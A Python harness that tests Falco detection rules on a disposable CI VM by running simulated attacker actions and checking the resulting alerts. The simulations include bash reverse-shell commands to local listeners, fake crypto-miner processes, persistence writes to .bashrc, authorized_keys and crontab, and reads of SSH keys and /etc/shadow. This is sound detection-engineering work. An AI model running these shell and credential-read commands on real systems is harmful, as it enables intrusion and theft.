#!/usr/bin/env python3
"""Rule cases and runner-like noise for the native Falco lab (disposable CI VM only).

Run as root: exercise.py cases | noise | metrics. Alerts are read from the
journal; only rule names, field names, process names and counters are printed.
"""
import collections
import json
import os
import pwd
import re
import shutil
import socket
import subprocess
import sys
import threading
import time

CI = "ci-runner"
HOME = f"/home/{CI}"
WORK = f"{HOME}/work-lab"
LAB = "/srv/tg-lab"
UNIT = "falco-modern-bpf.service"
FORBIDDEN_FIELD = re.compile(r"cmdline|args|\.env|exeline")


def run(argv, timeout=60, cwd=WORK):
    return subprocess.run(argv, cwd=cwd, stdin=subprocess.DEVNULL, stdout=subprocess.DEVNULL,
                          stderr=subprocess.DEVNULL, timeout=timeout, check=False).returncode


def as_user(script, user=CI, timeout=60):
    return run(["runuser", "-u", user, "--", "/bin/bash", "-c", script], timeout=timeout)


def journal(since):
    out = subprocess.run(["journalctl", "-u", UNIT, "-o", "cat", "--no-pager", f"--since=@{since}"],
                         capture_output=True, text=True, check=True).stdout
    alerts = []
    for line in out.splitlines():
        if line.startswith("{"):
            alerts.append(json.loads(line))
    return alerts


def write(path, content, mode=0o644, owner=CI):
    with open(path, "w", encoding="utf-8") as handle:
        handle.write(content)
    os.chmod(path, mode)
    if owner:
        shutil.chown(path, owner, owner)


def binary(source, target):
    os.makedirs(os.path.dirname(target), exist_ok=True)
    shutil.copy(source, target)
    os.chmod(target, 0o755)


def primary_address():
    with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as probe:
        probe.connect(("192.0.2.1", 9))
        return probe.getsockname()[0]


def listener(address):
    server = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    server.bind((address, 0))
    server.listen(4)
    server.settimeout(20)

    def serve():
        try:
            while True:
                peer, _ = server.accept()
                peer.sendall(b"exit\n")
                time.sleep(1)
                peer.close()
        except OSError:
            pass

    threading.Thread(target=serve, daemon=True).start()
    return server.getsockname()[1]


def real_sshd(address):
    """One connection to the system sshd, as any login attempt from the Internet."""
    with socket.socket() as probe:
        probe.bind((address, 0))
        port = probe.getsockname()[1]
    key = f"{LAB}/sshd_key"
    run(["/usr/bin/ssh-keygen", "-q", "-t", "ed25519", "-N", "", "-f", key])
    write(f"{LAB}/sshd_config", f"ListenAddress {address}:{port}\nHostKey {key}\nPidFile none\n", owner="root")
    os.makedirs("/run/sshd", mode=0o755, exist_ok=True)
    server = subprocess.Popen(["/usr/sbin/sshd", "-D", "-f", f"{LAB}/sshd_config"])
    try:
        for _ in range(20):
            try:
                with socket.create_connection((address, port), timeout=5) as peer:
                    assert peer.recv(4) == b"SSH-"
                return port
            except ConnectionRefusedError:
                time.sleep(0.5)
        raise RuntimeError("the lab sshd did not answer")
    finally:
        server.terminate()
        server.wait(10)


def connect(address, port):
    code = ("import socket,sys\ns=socket.socket()\ns.setblocking(False)\n"
            f"s.connect_ex(('{address}',{port}))\n")
    as_user(f"/usr/bin/python3 -c \"{code}\"")


def setup():
    for path in (WORK, f"{HOME}/.ssh", f"{HOME}/actions"):
        os.makedirs(path, exist_ok=True)
        shutil.chown(path, CI, CI)
    os.chmod(HOME, 0o755)
    os.makedirs(f"{LAB}/world", exist_ok=True)
    os.chmod(f"{LAB}/world", 0o1777)
    # Synthetic fixtures: no real key or credential exists here.
    write(f"{HOME}/.ssh/id_ed25519", "lab fixture, not a key\n", 0o600)
    write(f"{HOME}/.ssh/id_ed25519.pub", "lab fixture, not a key\n")
    write(f"{HOME}/actions/.credentials_rsaparams", "lab fixture\n", 0o600)
    write("/etc/tg-lab.env", "LAB_FIXTURE=1\n", owner=None)
    write("/etc/tg-health.env", "LAB_FIXTURE=1\n", owner=None)
    write(f"{LAB}/health.sh", "#!/usr/bin/env bash\n. /etc/tg-health.env\n", 0o755, owner=None)
    write(f"{LAB}/other.sh", "#!/usr/bin/env bash\n. /etc/tg-health.env\n", 0o755, owner=None)
    write(f"{LAB}/secret.conf", "lab fixture\n", owner=None)
    for name in ("xmrig", "xmrigx", "tgstratpos", "tgstratneg", "tgworkexec"):
        binary("/usr/bin/true", f"{WORK}/{name}")
    binary("/usr/bin/cat", f"{WORK}/Runner.Listener")
    binary("/bin/bash", f"{WORK}/go")
    binary("/usr/bin/true", "/tmp/tgtmpexec")
    binary("/usr/bin/true", "/tmp/go-build9/b001/tggobuild")
    binary("/usr/bin/true", "/dev/shm/tgshmexec")
    write("/var/tmp/tgscript.sh", "#!/bin/sh\nexit 0\n", 0o755)


def cases():
    setup()
    since = int(time.time()) - 1
    address = primary_address()
    shell_port, loop_port, out_port = listener(address), listener("127.0.0.1"), listener(address)
    fake_port, sshd_port = listener(address), real_sshd(address)

    as_user("./xmrig; ./xmrigx; true")
    as_user("./tgstratpos stratum+tcp://pool.invalid:1; ./tgstratneg https://example.invalid; true")
    connect("192.0.2.1", 3333)
    connect("192.0.2.2", 443)
    as_user("/tmp/tgtmpexec; /usr/bin/bash /var/tmp/tgscript.sh; ./tgworkexec; true")
    as_user("./go -c '/tmp/go-build9/b001/tggobuild; true'; true")
    as_user("/dev/shm/tgshmexec; true")
    as_user(f"timeout 10 /bin/bash -c '/bin/bash -i >& /dev/tcp/{address}/{shell_port} 0>&1'; true")
    as_user(f"timeout 10 /bin/bash -c '/bin/bash -i >& /dev/tcp/127.0.0.1/{loop_port} 0>&1'; true")
    as_user(f"echo probe > /dev/tcp/{address}/{out_port}; true")
    binary("/bin/bash", f"{LAB}/fake/sshd")
    as_user(f"timeout 10 {LAB}/fake/sshd -c '{LAB}/fake/sshd -i >& /dev/tcp/{address}/{fake_port} 0>&1'; true")
    as_user(f"echo x | /usr/bin/tee -a {HOME}/.bashrc; true")
    as_user(f"echo x | /usr/bin/tee {WORK}/bashrc.txt; true")
    as_user(f"echo x | /usr/bin/tee {LAB}/world/.zshrc", user="nobody")
    as_user(f"echo k > ak.tmp; /usr/bin/mv ak.tmp {HOME}/.ssh/authorized_keys; "
            "echo k > other.tmp; /usr/bin/mv other.tmp other.moved; true")
    as_user("/usr/bin/crontab -l; true")
    listed = int(time.time())
    time.sleep(2)
    scheduled = int(time.time())
    as_user("echo '# lab' | /usr/bin/crontab -; true")
    as_user(f"echo x | /usr/bin/tee {LAB}/world/tgoutside; true")
    as_user(f"echo x | /usr/bin/tee {WORK}/tginside /tmp/tginside; true")
    as_user(f"echo x | /usr/bin/tee {LAB}/world/tgother", user="nobody")
    as_user(f"/usr/bin/cat {HOME}/.ssh/id_ed25519 /etc/tg-lab.env {HOME}/actions/.credentials_rsaparams "
            f"{LAB}/secret.conf {HOME}/.ssh/id_ed25519.pub; true")
    as_user(f"./Runner.Listener {HOME}/actions/.credentials_rsaparams; true")
    run(["/usr/bin/systemd-run", "--wait", "--collect", "--quiet", f"{LAB}/health.sh"])
    run(["/usr/bin/systemd-run", "--wait", "--collect", "--quiet", "--uid=nobody", f"{LAB}/other.sh"])
    run([f"{LAB}/health.sh"])
    run(["/usr/bin/cat", "/etc/tg-health.env"])
    run(["/usr/bin/cat", "/etc/shadow"])
    run(["/usr/bin/cat", "/etc/hostname"])
    time.sleep(8)
    alerts = journal(since)

    def field(key, value):
        return lambda f: str(f.get(key)) == str(value)

    def both(*checks):
        return lambda f: all(check(f) for check in checks)

    def starts(key, value):
        return lambda f: str(f.get(key, "")).startswith(value)

    miner, stratum = "TG Known miner process", "TG Stratum protocol on command line"
    pool, temp = "TG Outbound connection to a usual mining pool port", "TG Execution from a temporary directory"
    revshell = "TG Standard input redirected to a network connection"
    persist = "TG CI account wrote a persistence file"
    moved = "TG CI account moved or linked a file onto a persistence path"
    task = "TG CI account scheduled or enabled a task"
    outside = "TG CI account wrote outside its work and temporary directories"
    secret = "TG Private key or secret file read"
    health = field("fd.name", "/etc/tg-health.env")
    shm, sensitive = "Execution from /dev/shm", "Read sensitive file untrusted"

    table = [
        ("miner name", miner, field("proc.name", "xmrig"), True),
        ("near miner name", miner, field("proc.name", "xmrigx"), False),
        ("stratum URL", stratum, field("proc.name", "tgstratpos"), True),
        ("https URL", stratum, field("proc.name", "tgstratneg"), False),
        ("pool port 3333", pool, field("fd.sport", 3333), True),
        ("port 443", pool, field("fd.sport", 443), False),
        ("exec from /tmp", temp, field("proc.name", "tgtmpexec"), True),
        ("script in /var/tmp", temp, both(field("proc.name", "bash"), field("proc.pname", "bash")), True),
        ("exec from work dir", temp, field("proc.name", "tgworkexec"), False),
        ("go build cache exception", temp, field("proc.name", "tggobuild"), False),
        ("exec from /dev/shm", shm, field("proc.name", "tgshmexec"), True),
        ("shm rule, work dir", shm, field("proc.name", "tgworkexec"), False),
        ("reverse shell", revshell, field("fd.sport", shell_port), True),
        ("shell renamed sshd", revshell, field("fd.sport", fake_port), True),
        ("connection accepted by sshd", revshell, field("fd.sport", sshd_port), False),
        ("loopback redirect", revshell, field("fd.sport", loop_port), False),
        ("stdout-only probe", revshell, field("fd.sport", out_port), False),
        ("CI appends .bashrc", persist, field("fd.name", f"{HOME}/.bashrc"), True),
        ("CI writes bashrc.txt", persist, field("fd.name", f"{WORK}/bashrc.txt"), False),
        ("other user .zshrc", persist, field("fd.name", f"{LAB}/world/.zshrc"), False),
        ("move onto authorized_keys", moved, field("fs.path.target", f"{HOME}/.ssh/authorized_keys"), True),
        ("ordinary move", moved, lambda f: str(f.get("fs.path.target", "")).endswith("other.moved"), False),
        ("crontab write", task, field("proc.name", "crontab"), True),
        ("write outside work dirs", outside, field("fd.name", f"{LAB}/world/tgoutside"), True),
        ("write inside work dir", outside, starts("fd.name", f"{WORK}/tginside"), False),
        ("write in /tmp", outside, field("fd.name", "/tmp/tginside"), False),
        ("other user outside", outside, field("fd.name", f"{LAB}/world/tgother"), False),
        ("SSH private key", secret, field("fd.name", f"{HOME}/.ssh/id_ed25519"), True),
        ("service .env file", secret, field("fd.name", "/etc/tg-lab.env"), True),
        ("service script sourcing its own file", secret,
         both(health, field("proc.pname", "systemd"), field("user.name", "root")), False),
        ("other service script on that file", secret, both(health, field("user.name", "nobody")), True),
        ("same script outside systemd", secret, both(health, field("proc.pname", "python3")), True),
        ("other program on that file", secret, both(health, field("proc.name", "cat")), True),
        ("runner credential by cat", secret,
         both(field("fd.name", f"{HOME}/actions/.credentials_rsaparams"), field("proc.name", "cat")), True),
        ("declared secret file", secret, field("fd.name", f"{LAB}/secret.conf"), True),
        ("public key", secret, field("fd.name", f"{HOME}/.ssh/id_ed25519.pub"), False),
        ("credential by Runner.Listener", secret, field("proc.name", "Runner.Listener"), False),
        ("upstream shadow read", sensitive, field("fd.name", "/etc/shadow"), True),
        ("upstream ordinary read", sensitive, field("fd.name", "/etc/hostname"), False),
    ]
    failed = 0
    for name, rule, check, expected in table:
        hit = any(a["rule"] == rule and check(a.get("output_fields") or {}) for a in alerts)
        ok = hit == expected
        failed += not ok
        print(f"{'PASS' if ok else 'FAIL'}: {'detects' if expected else 'ignores'} {name} [{rule}]")

    # "crontab -l" ran alone before the pause: it must not count as scheduling.
    early = [a for a in journal(since) if a["rule"] == task and alert_epoch(a) <= listed + 1]
    print(f"{'FAIL' if early else 'PASS'}: ignores crontab -l [{task}] (write issued at +{scheduled - since}s)")
    failed += bool(early)

    syscall = [a for a in alerts if a.get("source") == "syscall"]
    keys = sorted({k for a in syscall for k in (a.get("output_fields") or {})})
    bad = [k for k in keys if FORBIDDEN_FIELD.search(k)]
    text = [a for a in syscall if "output" in a]
    print("FIELDS:", ", ".join(keys))
    print("TOP LEVEL:", ", ".join(sorted({k for a in syscall for k in a})))
    print(f"{'FAIL' if bad or text else 'PASS'}: no command line, argument or environment field in {len(syscall)} alerts")
    failed += bool(bad or text)
    if failed:
        # Disposable VM with synthetic data: rule and process names help diagnosis.
        seen = collections.Counter((a["rule"], (a.get("output_fields") or {}).get("proc.name")) for a in alerts)
        for (rule, proc), count in sorted(seen.items(), key=str):
            print(f"SEEN: {count} x {rule} ({proc})")
        sys.exit(f"{failed} case(s) failed")


def alert_epoch(alert):
    stamp = alert["time"][:19]
    return int(subprocess.run(["date", "-u", "-d", stamp, "+%s"], capture_output=True, text=True,
                              check=True).stdout)


def unit_value(name):
    return subprocess.run(["systemctl", "show", UNIT, "-p", name, "--value"], capture_output=True,
                          text=True, check=True).stdout.strip()


def usage(label, start_cpu, start):
    cpu = (int(unit_value("CPUUsageNSec")) - start_cpu) / 1e9
    wall = time.time() - start
    print(f"USAGE {label}: cpu={100 * cpu / wall:.1f}% of one core over {wall:.0f}s, "
          f"memory={int(unit_value('MemoryCurrent')) / 1048576:.0f}MiB, "
          f"peak={int(unit_value('MemoryPeak')) / 1048576:.0f}MiB")


def noise():
    since = int(time.time())
    start_cpu, start = int(unit_value("CPUUsageNSec")), time.time()
    env = f"export HOME={HOME}; cd {WORK}; "
    steps = [
        ("npm install", env + "mkdir -p js && cd js && npm init -y && npm install --no-audit --no-fund express", CI),
        ("C build", env + "printf 'int main(void){return 0;}\\n' > h.c && gcc -O2 -o h h.c && ./h", CI),
        ("pip install", env + "python3 -m venv v && v/bin/pip install -q requests", CI),
        ("git commit", env + "git init -q r && cd r && echo a > a && git add a && "
                             "git -c user.name=lab -c user.email=lab@invalid commit -qm a", CI),
        ("archive", env + "tar czf /tmp/js.tgz js && mkdir -p /tmp/x && tar xzf /tmp/js.tgz -C /tmp/x", CI),
        ("docker build and run", "d=$(mktemp -d) && cd $d && printf 'FROM alpine:3.21\\nRUN apk add --no-cache curl\\n' "
                                 "> Dockerfile && docker build -q -t tg-noise . && docker run --rm --memory 256m "
                                 "--cpus 1 tg-noise sh -c 'curl -sSfI https://falco.org >/dev/null' && "
                                 "docker rmi tg-noise", "root"),
        ("apt install", "DEBIAN_FRONTEND=noninteractive apt-get install -y -q --no-install-recommends cowsay", "root"),
        ("exec and write burst", env + "for i in $(seq 3000); do /usr/bin/true; echo $i > burst.$((i % 50)); done", CI),
    ]
    for label, script, user in steps:
        began = time.time()
        rc = run(["/bin/bash", "-c", script], timeout=240) if user == "root" else as_user(script, timeout=240)
        print(f"NOISE {label}: rc={rc} in {time.time() - began:.0f}s")
    time.sleep(8)
    usage("under runner-like load", start_cpu, start)
    counts = collections.Counter()
    for alert in journal(since):
        if alert.get("source") == "syscall":
            counts[(alert["rule"], (alert.get("output_fields") or {}).get("proc.name"))] += 1
    print(f"NOISE alerts: {sum(counts.values())}")
    for (rule, proc), count in sorted(counts.items(), key=lambda item: -item[1])[:25]:
        print(f"NOISE alert: {count} x {rule} ({proc})")


def idle():
    time.sleep(10)
    start_cpu, start = int(unit_value("CPUUsageNSec")), time.time()
    time.sleep(60)
    usage("idle", start_cpu, start)


def metrics():
    time.sleep(16)
    snapshots = [a for a in journal(0) if str(a.get("rule", "")).startswith("Falco internal")]
    if not snapshots:
        sys.exit("FAIL: no internal metrics snapshot")
    fields = snapshots[-1].get("output_fields") or {}
    print("METRICS rules:", ", ".join(sorted({a["rule"] for a in snapshots})))
    print("METRICS fields:", ", ".join(sorted(fields)))
    for key in sorted(fields):
        if key in ("scap.n_evts", "scap.n_drops", "falco.memory_rss", "falco.memory_pss", "falco.cpu_usage_perc") \
                or key.startswith("scap.n_drops_buffer_total"):
            print(f"METRICS {key}={fields[key]}")
    address = primary_address()
    exposed = sorted(k for k, v in fields.items() if address in str(v))
    # Falco 0.45.2 always adds interface addresses to this record: it must never leave the host whole.
    print(f"INFO: metrics fields carrying a host address: {', '.join(exposed) or 'none'}")
    print(f"METRICS alerts total={len([a for a in journal(0) if a.get('source') == 'syscall'])}")


if __name__ == "__main__":
    if os.geteuid() != 0 or os.environ.get("TG_FALCO_LAB") != "disposable":
        sys.exit("disposable lab only")
    pwd.getpwnam(CI)
    {"cases": cases, "idle": idle, "noise": noise, "metrics": metrics}[sys.argv[1]]()
